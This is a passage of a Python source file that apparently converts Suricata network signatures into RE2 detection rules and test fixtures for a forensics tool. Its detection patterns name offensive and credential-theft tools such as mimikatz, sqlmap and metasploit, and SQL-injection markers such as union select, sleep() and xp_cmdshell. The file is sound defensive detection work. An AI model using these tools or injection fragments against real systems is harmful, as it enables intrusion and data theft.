         r"^\s*:\s*\x22(?:[^\x22]{0,39}[^\x22A-Za-z])?(?i:sqlmap|metasploit|msfvenom|msfconsole|hydra|hashcat|netexec|crackmapexec|enum4linux|impacket|kerbrute|certipy|mimikatz|bloodhound)(?:[^a-z]|$)", "exact")],
    "3801045": [
        (r"^\s*:\s*\{(?:\s*\x22_meta\x22\s*:\s*\{[^{}]*\}\s*,)?\s*\x22name\x22\s*:\s*\x22[^\x22]{0,40}(?<![A-Za-z])(?i:nuclei|nikto|gobuster|ffuf|feroxbuster|dirsearch|wpscan|sqlmap|metasploit|msfvenom|msfconsole|hydra|hashcat|netexec|crackmapexec|enum4linux|impacket|kerbrute|certipy|mimikatz|bloodhound)(?![a-z])",
         r"^\s*:\s*\{(?:\s*\x22_meta\x22\s*:\s*\{[^{}]*\}\s*,)?\s*\x22name\x22\s*:\s*\x22(?:[^\x22]{0,39}[^\x22A-Za-z])?(?i:nuclei|nikto|gobuster|ffuf|feroxbuster|dirsearch|wpscan|sqlmap|metasploit|msfvenom|msfconsole|hydra|hashcat|netexec|crackmapexec|enum4linux|impacket|kerbrute|certipy|mimikatz|bloodhound)(?:[^a-z]|$)", "exact")],
    # Backreferences have no RE2 form. The port repeats the captured
    # sub-pattern instead of the captured text: a superset (COVERED-SUPERSET).
    "3817409": [(r"=(vgl[0-9a-f]{8})&[^&=]{1,64}=\1(?:&|$)", r"=(vgl[0-9a-f]{8})&[^&=]{1,64}=vgl[0-9a-f]{8}(?:&|$)", "superset")],
    "3817410": [(r"\x22(vgl[0-9a-f]{8})\x22, \x22[^\x22]{1,64}\x22: \x22\1\x22", r"\x22(vgl[0-9a-f]{8})\x22, \x22[^\x22]{1,64}\x22: \x22vgl[0-9a-f]{8}\x22", "superset")],
    "3817411": [(r"[?&][^&=]{1,64}=(vgl[0-9a-f]{8})&[^&=]{1,64}=\1(?:&|$)", r"[?&][^&=]{1,64}=(vgl[0-9a-f]{8})&[^&=]{1,64}=vgl[0-9a-f]{8}(?:&|$)", "superset")],
}
# 3801122/3801123: the same SQLi marker pattern; (?!\d) after \1 only
# stops a longer number, which \d+ already allows, so it is dropped too.
_SQLI = r"union(?:\s|\+|\/\*.*?\*\/)+(?:all(?:\s|\+|\/\*.*?\*\/)+)?select|['\x22)\d](?:\s|\+)*(?:and|or)(?:\s|\+)+\(?['\x22]?(\d+)['\x22]?\)?(?:\s|\+)*=(?:\s|\+)*\(?['\x22]?"
_SQLI_TAIL = r"|(?:sleep|benchmark|pg_sleep|extractvalue|updatexml)\(|waitfor(?:\s|\+)+delay|information_schema|xp_cmdshell|@@version"
PCRE_ONLY["3801122"] = PCRE_ONLY["3801123"] = [(_SQLI + r"\1(?!\d)" + _SQLI_TAIL, _SQLI + r"\d+" + _SQLI_TAIL, "superset")]


def pcre_only(pat):
    """True when pat uses a lookaround or a backreference."""
    return bool(re.search(r"\(\?<?[=!]|(?<!\\)(?:\\\\)*\\[1-9]", pat))


def _scan_group_end(p, i):
    """Index of the ')' closing the group that holds position i, or len(p)."""
    depth, cls = 0, False
    while i < len(p):
        c = p[i]
        if c == "\\":
            i += 2
            continue
        if cls:
            cls = c != "]"
        elif c == "[":
            cls = True
            if p[i + 1:i + 2] == "^":
                i += 1
            if p[i + 1:i + 2] == "]":
                i += 1
        elif c == "(":
            depth += 1
        elif c == ")":
            if depth == 0:
                return i
            depth -= 1
        i += 1
    return len(p)


def _nothing_after(p, i):
    """True when no token can consume input after position i: only group
    ends (with a quantifier) and alternatives that close their group."""
    while i < len(p):
        if p[i] == ")":
            i += 1
            while i < len(p) and p[i] in "?*+":
                i += 1
        elif p[i] == "|":
            i = _scan_group_end(p, i + 1)
        else:
            return False
    return True


WS = r"\t\n\v\f\r "  # PCRE2 \s: RE2's \s lacks \v


def pcre_to_re2(p, multiline):
    """A PCRE pattern (no lookaround, no backreference) as an RE2 pattern
    with the same matches on ASCII input, or Unsupported."""
    out, i, cls = [], 0, False
    while i < len(p):
        c = p[i]
        if c == "\\":
            if i + 1 >= len(p):
                raise Unsupported("pcre: trailing backslash")
            e = p[i + 1]
            i += 2
            if e == "x":
                h = p[i:i + 2]
                if not re.fullmatch(r"[0-9a-fA-F]{2}", h) or int(h, 16) >= 0x80:
                    raise Unsupported(f"pcre: \\x{h} (only \\x00-\\x7f)")
                out.append("\\x" + h.lower())
                i += 2
            elif e == "s":
                out.append(WS if cls else "[" + WS + "]")
            elif e == "S":
                if cls:
                    raise Unsupported("pcre: \\S inside a class")
                out.append("[^" + WS + "]")
            elif e in "dDwWtnrfAz" or (e in "bB" and not cls):
                out.append("\\" + e)
            elif e.isalnum():
                raise Unsupported(f"pcre: \\{e}")
            elif e == " ":
                out.append(" ")
            else:
                out.append("\\" + e)
            continue
        if cls:
            if c == "[" and p[i + 1:i + 2] == ":":
                raise Unsupported("pcre: POSIX class")
            if c == "]":
                cls = False
            out.append(c)
            i += 1
            continue
        if ord(c) >= 0x80:
            raise Unsupported("pcre: non-ASCII character")
        if c == "[":
            cls = True
            j = i + 1
            if p[j:j + 1] == "^":
                j += 1
            if p[j:j + 1] == "]":
                j += 1
            out.append(p[i:j].replace("]", "\\]"))
            i = j
            continue
        if c == "(" and p[i + 1:i + 2] == "?":
            m = re.match(r"\(\?([ims]*(?:-[ims]+)?):", p[i:])
            if not m:
                raise Unsupported(f"pcre: group {p[i:i + 4]!r}")
            out.append(m.group(0))
            i += len(m.group(0))
            continue
        if c == "{":
            m = re.match(r"\{(\d+)(,(\d*))?\}", p[i:])
            if not m:
                out.append("\\{")
                i += 1
                continue
            if max(int(m.group(1)), int(m.group(3) or 0)) > 1000:
                raise Unsupported("pcre: repeat count over 1000")
            out.append(m.group(0))
            i += len(m.group(0))
        elif c == "$" and not multiline:
            # PCRE $ is the end or before a final newline; consuming the
            # newline is the same match when nothing can follow.
            if not _nothing_after(p, i + 1):
                raise Unsupported("pcre: $ followed by more pattern")
            out.append(r"(?:\n?\z)")
            i += 1
            continue
        else:
            out.append(c)
            i += 1
        if p[i:i + 1] == "+" and c in "*+?{":
            raise Unsupported("pcre: possessive quantifier")
    if cls:
        raise Unsupported("pcre: unterminated class")
    return "".join(out)


def suri_content(v):
    """A content value as text: |hex| runs decoded, \\-escapes resolved."""
    if len(v) < 2 or v[0] != '"' or v[-1] != '"':
        raise ValueError(f"content not quoted: {v[:40]}")
    out, hexmode, i, s = [], False, 0, v[1:-1]
    while i < len(s):
        c = s[i]
        if c == "|":
            hexmode = not hexmode
        elif hexmode:
            if c != " ":
                h = s[i:i + 2]
                if not re.fullmatch(r"[0-9a-fA-F]{2}", h):
                    raise ValueError(f"content hex {h!r}")
                out.append(chr(int(h, 16)))
                i += 1
        elif c == "\\":
            i += 1
            out.append(s[i])
        else:
            out.append(c)
        i += 1
    if hexmode:
        raise ValueError("content: unterminated |hex|")
    try:  # bytes >= 0x80 must be UTF-8 text: pcap bodies keep only that (endpoint printable)
        text = "".join(out).encode("latin-1").decode("utf-8")
    except UnicodeDecodeError:
        raise Unsupported("content: byte >= 0x80 that is not UTF-8")
    if any(ord(ch) >= 0x80 and not graphic(ch) for ch in text):
        raise Unsupported("content: non-printable UTF-8")
    return text


def graphic(ch):
    """Go unicode.IsGraphic: letters, marks, numbers, punctuation, symbols, spaces (Zs)."""
    cat = unicodedata.category(ch)
    return cat[0] in "LMNPS" or cat == "Zs"


def re_lit(s):
    """RE2 (and Python) escape of a literal."""
    out = []
    for ch in s:
        if (ch.isalnum() and ch.isascii()) or ch in " _-/:,=@'\"%&<>!#~`;" or ord(ch) >= 0x80:
            out.append(ch)  # non-ASCII is UTF-8 text (suri_content), the same rune in RE2
        elif 0x20 < ord(ch) < 0x7f:
            out.append("\\" + ch)
        else:
            out.append("\\x%02x" % ord(ch))
    return "".join(out)


def sigma_lit(s):
    return s.replace("\\", "\\\\").replace("*", "\\*").replace("?", "\\?")


def pcre_parts(v, sid):
    """(negated, RE2 pattern with its flags applied, relative, uri, superset)."""
    neg = v.startswith("!")
    m = re.fullmatch(r'"/(.*)/([A-Za-z]*)"', v[1:] if neg else v, re.S)
    if not m:
        raise ValueError(f"pcre {v[:40]!r}")
    pat, flags = m.group(1), m.group(2)
    if set(flags) - set("ismRU"):
        raise Unsupported(f"pcre flag {''.join(sorted(set(flags) - set('ismRU')))}")
    superset = False
    if pcre_only(pat):
        port = next((p for orig, p, kind in PCRE_ONLY.get(sid, []) if orig == pat), None)
        if port is None:
            sys.exit(f"sid {sid}: PCRE-only construct not in PCRE_ONLY: {pat}")
        superset = any(kind == "superset" for orig, _, kind in PCRE_ONLY[sid] if orig == pat)
        pat = port
    body = pcre_to_re2(pat, "m" in flags)
    fl = "".join(f for f in "ims" if f in flags)
    return neg, body, "R" in flags, "U" in flags, superset, fl


def native_chain(items, buf):
    """One chain (an independent item and the items relative to it) as
    an RE2 pattern."""
    out = []
    for n, it in enumerate(items):
        if it["t"] == "pcre":
            body = it["re"]
            if n and it["rel"]:
                if body.startswith("^"):
                    body = body[1:]
                    if "^" in body.replace("[^", "").replace("\\^", ""):
                        raise Unsupported("pcre R: ^ inside the pattern")
                else:
                    out.append(RE_ANY + "*")
            out.append(f"(?{it['flags']}:{body})" if it["flags"] else f"(?:{body})")
            continue
        lit = (f"(?i:{re_lit(it['lit'])})" if it.get("nocase") else re_lit(it["lit"]))
        d, w = it.get("distance"), it.get("within")
        if n == 0:
            off, dep = it.get("offset", 0), it.get("depth")
            if dep is not None:  # depth counts from offset (detect-depth.c)
                dep += off
            if d is not None or w is not None:  # relative to the buffer start
                off, dep = (d or 0), (None if w is None else (d or 0) + w)
            if it.get("startswith"):
                out.append(r"\A")
            elif off or dep is not None:
                hi = "" if dep is None else str(dep - len(it["lit"]))
                if dep is not None and dep < off + len(it["lit"]):
                    raise Unsupported("depth shorter than the content")
                out.append(r"\A" + RE_ANY + "{%d,%s}" % (off, hi))
        else:
            if "offset" in it or "depth" in it or it.get("startswith"):
                raise Unsupported("offset/depth/startswith on a relative content")
            d = d or 0
            if w is None:
                out.append(RE_ANY + ("{%d,}" % d if d else "*"))
            else:
                if w < len(it["lit"]):
                    raise Unsupported("within shorter than the content")
                out.append(RE_ANY + "{%d,%d}" % (d, d + w - len(it["lit"])))
        out.append(lit)
        if it.get("endswith"):
            if n != len(items) - 1:
                raise Unsupported("endswith before a relative content")
            out.append(r"\z")
    return "".join(out)


def bsize_re(v):
    m = re.fullmatch(r"\s*(<=|>=|<|>|=)?\s*(\d+)\s*(?:<>\s*(\d+))?\s*", v)
    if not m:
        raise Unsupported(f"bsize:{v}")
    op, a, b = m.group(1) or "=", int(m.group(2)), m.group(3)
    if b is not None:  # ranges are exclusive (8.7.12)
        if op != "=" or int(b) - a < 2:
            raise Unsupported(f"bsize:{v}")
        lo, hi = a + 1, int(b) - 1
    else:
        lo, hi = {"=": (a, a), "<": (0, a - 1), "<=": (0, a), ">": (a + 1, None), ">=": (a, None)}[op]
    if lo > 1000 or (hi is not None and (hi > 1000 or hi < lo)):
        raise Unsupported(f"bsize:{v}")
    return r"\A" + RE_ANY + "{%d,%s}" % (lo, "" if hi is None else hi) + r"\z"


def native_nets(spec, field, conds, negs):
    """A header address or port spec as conditions on field."""
    if spec == "any":
        return
    neg_all = spec.startswith("!")
    parts = spec[1:] if neg_all else spec
    parts = parts[1:-1].split(",") if parts.startswith("[") else [parts]
    pos, neg = [], []
    for p in parts:
        p = p.strip()
        no = p.startswith("!") != neg_all
        p = p.lstrip("!")
        if field.endswith("_port"):
            if re.fullmatch(r"\d+:\d+", p):
                lo, hi = map(int, p.split(":"))
                if hi - lo > 63:
                    raise Unsupported(f"port range {p}")
                vals = [str(x) for x in range(lo, hi + 1)]
            elif re.fullmatch(r"\d+", p):
                vals = [p]
            else:
                raise Unsupported(f"port {p}")
            (neg if no else pos).append(("num", vals))
        elif p in NATIVE_NETS:
            home = NATIVE_NETS[p] == "home"
            (pos if home != no else neg).append(("home", ["%home_net%"]))
        else:
            try:
                ipaddress.ip_network(p, strict=False)
            except ValueError:
                raise Unsupported(f"address {p}")
            (neg if no else pos).append(("cidr", [p]))
    mods = {"num": ["num"], "home": ["cidr", "expand"], "cidr": ["cidr"]}
    if pos:
        if len({k for k, _ in pos}) != 1:
            raise Unsupported(f"mixed address list {spec}")
        conds.append({"field": field, "mods": mods[pos[0][0]], "values": [v for _, vs in pos for v in vs]})
    elif neg:
        conds.append({"field": field, "mods": ["re"], "values": [""]})  # the address is present
    for k, vs in neg:
        negs.append({"field": field, "mods": mods[k], "values": vs})


def native_conds(head, o, sid, setter=False):
    """The conditions of one signature: (conds, negs, buffers, superset,
    flowbits tested), or Unsupported naming the first keyword outside the
    subset. setter: the signature only sets a flow bit (noalert)."""
    proto = head[1]
    if proto not in NATIVE_PROTOS:
        raise Unsupported(f"protocol {proto}")
    if len(head) != 7 or head[4] != "->":
        raise Unsupported(f"header direction {' '.join(head[4:5])}")
    to_client, bufs, order, buf, transforms, superset, dsize, isset = None, {}, [], None, {}, False, None, []
    for k, v in o:
        if k in NATIVE_IGNORED or (setter and k == "noalert"):
            continue
        if k == "flow":
            for f in (x.strip() for x in v.split(",")):
                if f in ("to_server", "from_client"):
                    to_client = False
                elif f in ("to_client", "from_server"):
                    to_client = True
                elif f != "established":
                    raise Unsupported(f"flow:{f}")
        elif k in NATIVE_BUFFERS and k != "pkt":
            buf = k
            if k not in bufs:
                bufs[k] = []
                order.append(k)
        elif k == "content":
            if buf is None:  # the raw stream: the payload prefix pcap keeps
                buf, bufs["pkt"] = "pkt", []
                order.append("pkt")
            neg = v.startswith("!")
            lit = suri_content(v[1:] if neg else v)
            if buf in BODY_BUFS and re.search(r"[\x00-\x08\x0b\x0c\x0e-\x1f\x7f]", lit):
                raise Unsupported("content: control byte on a body buffer (pcap keeps bodies printable)")
            if buf not in BODY_BUFS and re.search(r"[^\x00-\x7f]", lit):
                raise Unsupported("content: byte >= 0x80")
            bufs[buf].append({"t": "content", "neg": neg, "lit": lit})
        elif k in ("nocase", "startswith", "endswith", "depth", "offset", "distance", "within"):
            last = bufs[buf][-1] if buf and bufs[buf] else None
            if last is None or last["t"] != "content":
                raise Unsupported(f"{k} without a content")
            if k == "nocase" and any(ch.lower() != ch.upper() for ch in last["lit"] if ord(ch) >= 0x80):
                raise Unsupported("nocase on non-ASCII letters (RE2 folds Unicode, Suricata only ASCII)")
            if k in ("nocase", "startswith", "endswith"):
                last[k] = True
            elif not re.fullmatch(r"\d{1,4}", v):
                raise Unsupported(f"{k}:{v}")
            else:
                last[k] = int(v)
        elif k == "pcre":
            neg, body, rel, uri, sup, fl = pcre_parts(v, sid)
            superset = superset or sup
            b = "http.uri" if uri else buf or "pkt"
            if b in BODY_BUFS and re.search(r"\\x(0[0-8bcef]|1[0-9a-f]|7f)", body):
                raise Unsupported("pcre: control byte on a body buffer (pcap keeps bodies printable)")
            if b not in bufs:
                bufs[b] = []
                order.append(b)
            bufs[b].append({"t": "pcre", "neg": neg, "re": body, "rel": rel and not uri, "flags": fl})
        elif k == "bsize":
            if buf is None:
                raise Unsupported("bsize without a sticky buffer")
            bufs[buf].append({"t": "bsize", "neg": False, "re": bsize_re(v)})
        elif k == "dotprefix":
            if buf is None or bufs[buf]:
                raise Unsupported("dotprefix not first on its buffer")
            transforms[buf] = "dotprefix"
        elif k == "threshold" and re.match(r"\s*type\s+limit\b", v):
            continue  # limit rate-limits alerts; it does not change what matches
        elif k == "flowbits" and v.startswith("set,"):
            continue  # only a rule testing the bit reads it
        elif k == "flowbits" and re.fullmatch(r"isset,[\w.]+", v) and not setter:
            isset.append(v[6:])
        elif k == "dsize" and re.fullmatch(r"\d{1,5}", v):
            dsize = v  # Suricata: the packet payload size; pcap keeps the first segment's
        else:
            raise Unsupported(k + (":" + v.split(",")[0] if k in ("flowbits", "threshold", "xbits") else ""))
    if proto != "ip" and not order:
        raise Unsupported("no sticky buffer (tcp header only)")
    conds, negs = [], []
    if dsize is not None:
        if to_client is None:
            raise Unsupported("dsize without flow direction")
        conds.append({"field": "tcp.toclient.first_segment_len" if to_client else "tcp.first_segment_len", "mods": ["num"], "values": [dsize]})
    src, sport, dst, dport = head[2], head[3], head[5], head[6]
    if to_client:  # the record's src_ip is the client, which this packet goes to
        src, sport, dst, dport = dst, dport, src, sport
    for spec, field in ((src, "src_ip"), (sport, "src_port"), (dst, "dest_ip"), (dport, "dest_port")):
        native_nets(spec, field, conds, negs)
    for b in order:
        req, resp = NATIVE_BUFFERS[b]
        if req and resp:
            if to_client is None:
                raise Unsupported(("content without a sticky buffer" if b == "pkt" else b) + " and without flow direction")
            field = resp if to_client else req
        else:
            if req is None and to_client is False:
                raise Unsupported(f"{b} (response buffer) with flow:to_server")
            field = req or resp
        chains = []
        for it in bufs[b]:
            if chains and (it.get("rel") or "distance" in it or "within" in it):
                if it["neg"] or chains[-1][0]["neg"]:
                    raise Unsupported("negated relative content")
                chains[-1].append(it)
            else:
                chains.append([it])
        if not chains:
            raise Unsupported(f"{b} with no content")
        caseless = b == "http.host"  # Suricata lowercases the host buffer
        for ch in chains:
            if caseless:
                for it in ch:
                    if it["t"] == "content":
                        if not it.get("nocase") and it["lit"] != it["lit"].lower():
                            raise Unsupported("http.host content with upper case")
                        it["nocase"] = True
                    elif it["t"] == "pcre" and "i" not in it["flags"]:
                        # On a lowercased buffer a pattern with no upper-case
                        # letter matches exactly when it matches caselessly.
                        bare = re.sub(r"\\x[0-9a-f]{2}|\\.", lambda m: "A" if re.fullmatch(r"\\x(4[1-9a-f]|5[0-9a])", m.group(0)) else "", it["re"])
                        if re.search("[A-Z]", bare):
                            raise Unsupported("http.host pcre with upper case")
                        it["flags"] = "".join(sorted(it["flags"] + "i"))
            it = ch[0]
            simple = len(ch) == 1 and it["t"] == "content" and not ({"offset", "depth", "distance", "within"} & set(it))
            if transforms.get(b) == "dotprefix":
                if not simple or not it["lit"].startswith("."):
                    raise Unsupported("dotprefix with other than one leading-dot content")
                # "." + buffer: a match at its start is the buffer starting
                # with the content less its dot.
                lit = re_lit(it["lit"][1:])
                body = (r"\A" if it.get("startswith") else r"(?:\A|\.)") + (f"(?i:{lit})" if it.get("nocase") else lit) + (r"\z" if it.get("endswith") else "")
                c = {"field": field, "mods": ["re"], "values": [body]}
            elif it["t"] in ("pcre", "bsize") and len(ch) == 1:
                c = {"field": field, "mods": ["re"], "values": [f"(?{it['flags']}:{it['re']})" if it.get("flags") else it["re"]]}
            elif simple:
                sw, ew = it.get("startswith"), it.get("endswith")
                mods = [] if sw and ew else ["startswith"] if sw else ["endswith"] if ew else ["contains"]
                c = {"field": field, "mods": mods + ([] if it.get("nocase") else ["cased"]), "values": [sigma_lit(it["lit"])]}
            else:
                c = {"field": field, "mods": ["re"], "values": [native_chain(ch, b)]}
            if len(c["values"][0]) > 2048:  # maxRegexLen, rulepack.go
                raise Unsupported("pattern over 2048 bytes")
            if it["neg"]:
                negs.append(c)
                conds.append({"field": field, "mods": ["re"], "values": [""]})  # a missing buffer never matches
            else:
                conds.append(c)
    return conds, negs, order, superset, isset


def native_rule(head, o, sid, tier1, setters):
    """TD_SURI_<sid>_NATIVE for one signature, or Unsupported naming the
    first keyword outside the subset. Returns (rule, superset). setters
    maps a flow bit to the (head, options, sid) of the signatures that set
    it. A bit is tested on the same transaction record: pcap pairs each
    request with its response, so the request a noalert setter reads and
    the response this rule reads are one record."""
    conds, negs, order, superset, isset = native_conds(head, o, sid)
    for bit in isset:
        src = setters.get(bit, [])
        if len(src) != 1:
            raise Unsupported(f"flowbits:isset with {len(src)} setters")
        sc, sn, _, ssup, _ = native_conds(*src[0], setter=True)
        if any(c["field"] in BODY_RESP_FIELDS for c in sc + sn):
            raise Unsupported("flowbits:isset set by a response")
        conds, negs, superset = conds + sc, negs + sn, superset or ssup
    uniq = []
    if not conds:
        raise Unsupported("nothing to match")
    for c in conds:
        if c not in uniq and not (c["values"] == [""] and any(o["field"] == c["field"] and o["values"] != [""] for o in conds)):
            uniq.append(c)
    negs = [c for n, c in enumerate(negs) if c not in negs[:n]]
    pcap = any(c["field"] in PCAP_FIELDS for c in uniq + negs)
    if pcap:  # a record without a body or payload fails on its first condition, before any address parse
        uniq.sort(key=lambda c: c["field"] not in PCAP_FIELDS)
    sels = {"match": [uniq]}
    for n, c in enumerate(negs, 1):
        sels[f"not_{n}"] = [[c]]
    cond = " and ".join(["match"] + [f"not not_{n}" for n in range(1, len(negs) + 1)])
    kws = [("content without a sticky buffer" if b == "pkt" else b) for b in order]
    r = dict(tier1)
    r.update(
        id=tier1["id"] + "_NATIVE",
        description=(f"AgentDFIR evaluates the vendored ThreatDefence Suricata signature sid {sid} itself over "
                     + ("pcap records" if pcap else "Suricata EVE and pcap records")
                     + f" (the {', '.join(kws) or 'address'} keywords as record fields)."
                     + (f" The flow bit {', '.join(isset)} is the setting signature's request on the same transaction." if isset else "")
                     + (" The signature's PCRE uses a backreference, which RE2 cannot run: this port repeats the captured pattern and is a superset." if superset else "")),
        false_positive_notes=("The same traffic Suricata would alert on, read from the fields AgentDFIR holds; $HOME_NET and $HTTP_SERVERS are --home-net (default RFC 1918). "
                              + ("Bodies and payloads exist only in pcap (cleartext HTTP and TCP); EVE and Zeek logs carry none." if pcap else "EVE http records carry headers only with dump-all-headers.")),
        match={"type": "fields", "logsource": {"product": "pcap" if pcap else "suricata", "category": "network"}, "selections": sels, "condition": cond})
    return r, superset



# ---------------------------------------------------------------- native fixtures
# One positive and one negative EVE event per native rule, built from the
# rule's own literals and patterns (the negative changes one character of
# one matched value). The events are checked here against a Python mirror
# of the matcher, and in Go by TestNetworkPackFixtures through the real
# EVE adapter and the real matcher, which is the proof.
FIX_TIME = "2026-12-13T10:00:00.000000+0000"
FIX_ADDRS = ["10.0.0.5", "203.0.113.10", "192.168.1.20", "198.51.100.7"]
HOME_NETS = ["10.0.0.0/8", "172.16.0.0/12", "192.168.0.0/16"]  # defaultPlaceholders, fields.go
REQ_HEADERS = {"http.cookie": "Cookie", "http.content_type": "Content-Type", "http.accept": "Accept", "http.accept_lang": "Accept-Language"}
RESP_HEADERS = {"http.response_cookie": "Set-Cookie", "http.response_content_type": "Content-Type", "http.server": "Server", "http.location": "Location"}
EVE_PATHS = {"http.http_method": "http.http_method", "http.url": "http.url", "http.http_user_agent": "http.http_user_agent",
             "http.hostname": "http.hostname", "http.status": "http.status", "dns.query": "dns.rrname", "tls.sni": "tls.sni",
             "tls.subject": "tls.subject", "tls.issuerdn": "tls.issuerdn",
             "ssh.client.software_version": "ssh.client.software_version", "ssh.server.software_version": "ssh.server.software_version"}


def py_re(p):
    """An RE2 pattern as a Python one (\\z is \\Z in Python)."""
    return re.sub(r"\\(.)", lambda m: "\\Z" if m.group(1) == "z" else m.group(0), p)


def sigma_re(v, mods):
    """Python mirror of sigmaPattern (fields.go) for the modifiers native rules use."""
    out, i = [], 0
    while i < len(v):
        c = v[i]
        if c == "\\" and i + 1 < len(v) and v[i + 1] in "*?\\":
            out.append(re.escape(v[i + 1]))
            i += 2
            continue
        out.append(".*" if c == "*" else "." if c == "?" else re.escape(c))
        i += 1
    body = "".join(out)
    if "contains" in mods or "endswith" in mods:
        body = ".*" + body
    if "contains" in mods or "startswith" in mods:
        body += ".*"
    return ("(?s)" if "cased" in mods else "(?is)") + "^" + body + r"\Z"


def cond_holds(c, raw):
    vals = raw.get(c["field"])
    if not vals:
        return False
    mods, vs = c["mods"], c["values"]
    if "num" in mods:
        return any(float(x) == float(v) for x in vals for v in vs if re.fullmatch(r"\s*-?\d+(\.\d+)?\s*", x))
    if "cidr" in mods:
        nets = [ipaddress.ip_network(n, strict=False) for v in vs for n in (HOME_NETS if v == "%home_net%" else [v])]
        return any(ipaddress.ip_address(x) in n for x in vals for n in nets if re.fullmatch(r"[0-9a-fA-F.:]+", x))
    pats = [py_re(v) if "re" in mods else sigma_re(v, mods) for v in vs]
    return any(re.search(p, x, re.A) for p in pats for x in vals)


def rule_holds(r, raw):
    s = r["match"]["selections"]
    return all(cond_holds(c, raw) for c in s["match"][0]) and not any(cond_holds(s[k][0][0], raw) for k in s if k != "match")


def header_block(lines, skip):
    """Python mirror of headerBuffer (endpoint/pcaphttp.go)."""
    order, vals, names = [], {}, {}
    for k, v in lines:
        if k.lower() == skip.lower():
            continue
        lk = k.lower()
        if lk not in vals:
            order.append(lk)
            names[lk] = k
        vals.setdefault(lk, []).append(v.strip())
    return "".join(f"{names[lk]}: {', '.join(vals[lk])}\r\n" for lk in order)


def header_get(lines, name):
    return ", ".join(v.strip() for k, v in lines if k.strip().lower() == name.lower())


def eve_raw(doc):
    """Python mirror of the Raw fields endpoint/suricata.go and the derived
    fields (rulepack/derived.go) give the native rules."""
    raw = {}

    def put(k, v):
        if v not in (None, ""):
            raw.setdefault(k, []).append(str(v))
    for k in ("src_ip", "dest_ip", "src_port", "dest_port"):
        put(k, doc.get(k))
    for field, path in EVE_PATHS.items():
        cur = doc
        for part in path.split("."):
            cur = cur.get(part) if isinstance(cur, dict) else None
        put(field, cur)
    h = doc.get("http", {})
    if "url" in h:
        put("http.uri", suricata_uri(h["url"]))
    for key, pre, skip, extra in (("request_headers", "http.", "Cookie", REQ_HEADERS), ("response_headers", "http.response_", "Set-Cookie", RESP_HEADERS)):
        lines = [(x["name"], x["value"]) for x in h.get(key, [])]
        if key == "request_headers":  # the adapter's cs-headers, read back as rulepack reqHeaders does
            cs = "\n".join(f"{k}: {v}" for k, v in lines).split("\n")
            lines = [tuple(ln.removesuffix("\r").split(":", 1)) for ln in cs if ":" in ln]
        if lines:
            put(pre + "header", header_block(lines, skip))
            names = list({k.lower(): k for k, _ in reversed(lines)}.values())[::-1]  # each once, first spelling, wire order
            put(pre + "header_names", "\r\n" + "\r\n".join(names) + "\r\n\r\n")
            for f, name in extra.items():
                put(f, header_get(lines, name))
    if "http.location" not in raw:
        put("http.location", h.get("redirect"))
    return raw


def suricata_uri(raw):
    """Python mirror of rulepack suricataURI, used only to check fixtures:
    path, query and fragment, decoded, separators folded, dots removed."""
    def dec(s, path):
        out, i = [], 0
        while i < len(s):
            c = s[i]
            if c == "%" and s[i + 1:i + 2] in ("u", "U") and re.fullmatch(r"[0-9a-fA-F]{4}", s[i + 2:i + 6]):
                c = chr(int(s[i + 4:i + 6], 16)) if s[i + 2:i + 4] == "00" else "?"
                i += 5
            elif c == "%" and s[i + 1:i + 2] not in ("u", "U") and re.fullmatch(r"[0-9a-fA-F]{2}", s[i + 1:i + 3]):
                c = chr(int(s[i + 1:i + 3], 16))
                i += 2
            if path and c == "\\":
                c = "/"
            if not (path and c == "/" and out and out[-1] == "/"):
                out.append(c)
            i += 1
        return "".join(out)
    if raw.startswith("/") and not re.search(r"[%\\]|//|/\.", raw):
        return raw
    if not raw.startswith("/") and ":" in raw:
        return None  # not mirrored: a fixture with an absolute target is not used for http.uri
    m = re.match(r"([^?#]*)(\?[^#]*)?(#.*)?$", raw, re.S)
    path = dec(m.group(1), True)
    segs, out = path.split("/"), []
    for n, sgm in enumerate(segs):  # dot removal for the paths fixtures use
        if sgm == "..":
            out = out[:-1]
        elif sgm != ".":
            out.append(sgm)
    path = "/".join(out) if path.startswith("/") or not path else "/".join(out)
    return path + ("?" + dec(m.group(2)[1:], False) if m.group(2) else "") + ("#" + dec(m.group(3)[1:], False) if m.group(3) else "")


def gen_string(node, pick):
    """A short string the parsed Python pattern matches; pick chooses the
    alternative of each branch."""
    out = []
    for op, av in node:
        name = str(op)
        if name == "LITERAL":
            out.append(chr(av))
        elif name == "NOT_LITERAL":
            out.append("x" if av != ord("x") else "y")
        elif name == "ANY":
            out.append("a")
        elif name == "IN":
            out.append(next(ch for ch in "-_/.=0aAx" + "".join(map(chr, range(0x20, 0x7f))) if in_class(av, ch)))
        elif name in ("MAX_REPEAT", "MIN_REPEAT", "POSSESSIVE_REPEAT"):
            lo, hi, sub = av
            out.append(gen_string(sub, pick) * (max(lo, 1) if pick % 2 and hi else lo))  # odd picks fill optional gaps
        elif name == "SUBPATTERN":
            out.append(gen_string(av[3], pick))
        elif name == "BRANCH":
            alts = av[1]
            out.append(gen_string(alts[min(pick, len(alts) - 1)], pick))
        elif name == "CATEGORY":
            out.append({"CATEGORY_DIGIT": "0", "CATEGORY_SPACE": " ", "CATEGORY_WORD": "a"}.get(str(av), "-"))
        elif name in ("AT",):
            continue
        else:
            raise Unsupported(f"fixture: {name}")
    return "".join(out)


def in_class(items, ch):
    o, neg = ord(ch), False
    hit = False
    for op, av in items:
        name = str(op)
        if name == "NEGATE":
            neg = True
        elif name == "LITERAL":
            hit = hit or o == av
        elif name == "RANGE":
            hit = hit or av[0] <= o <= av[1]
        elif name == "CATEGORY":
            hit = hit or bool(re.fullmatch({"CATEGORY_DIGIT": r"\d", "CATEGORY_NOT_DIGIT": r"\D", "CATEGORY_SPACE": r"\s",
                                            "CATEGORY_NOT_SPACE": r"\S", "CATEGORY_WORD": r"\w", "CATEGORY_NOT_WORD": r"\W"}[str(av)], ch, re.A))
    return hit != neg


def cond_pattern(c):
    return py_re(c["values"][0]) if "re" in c["mods"] else sigma_re(c["values"][0], c["mods"])


def gen_value(conds, pick):
    """Candidate values that satisfy every condition on one field: each
    condition's own string, then all of them joined start-anchored first
    and end-anchored last, each also with a character around it (header
    values lose trailing spaces)."""
    parts, kinds = [], []
    for c in conds:
        parts.append(gen_string(sre_parse.parse(cond_pattern(c), re.A), pick))
        v, m = c["values"][0], c["mods"]
        if "re" in m:
            kinds.append(0 if re.match(r"(\(\?[a-z]*:)*(\^|\\A)", v) else 2 if re.search(r"(\\z|\$)\)*$", v) else 1)
        else:
            kinds.append(1 if "contains" in m else 2 if "endswith" in m else 0)
